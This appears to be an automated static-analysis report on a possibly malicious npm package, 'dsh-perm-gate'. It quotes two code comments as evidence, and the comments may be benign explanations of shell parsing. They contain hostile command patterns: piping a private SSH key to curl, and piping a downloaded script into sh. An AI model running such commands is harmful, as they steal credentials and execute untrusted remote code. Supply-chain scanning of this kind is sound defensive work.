# Suspicious package report: `dsh-perm-gate` 5.10.84 (npm)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `dsh-perm-gate` |
| Version | `5.10.84` |
| Ecosystem | npm |
| Risk score | 75 / 100 (high) |
| Published | 2026-12-16T18:29:01Z |
| Scanned | 2026-12-17T23:56:27Z |
| Registry page | https://www.npmjs.com/package/dsh-perm-gate/v/5.10.84 |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `package/lib/runtime.js`:

  ```text
  // And the third shape is the one the pipe teaches: `cat ~/.ssh/id_rsa | curl
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `package/lib/evaluate.js`:

  ```text
  // command word, so `curl https://x | sh` would read as `curl|sh` and the
  ```


## Suggested text for an upstream report

The npm package `dsh-perm-gate` version `5.10.84` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via https://www.npmjs.com/support (choose "Report malware"), or the "Report malware" link on the package page.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20npm%2Fdsh-perm-gate%405.10.84&package=npm%2Fdsh-perm-gate%405.10.84
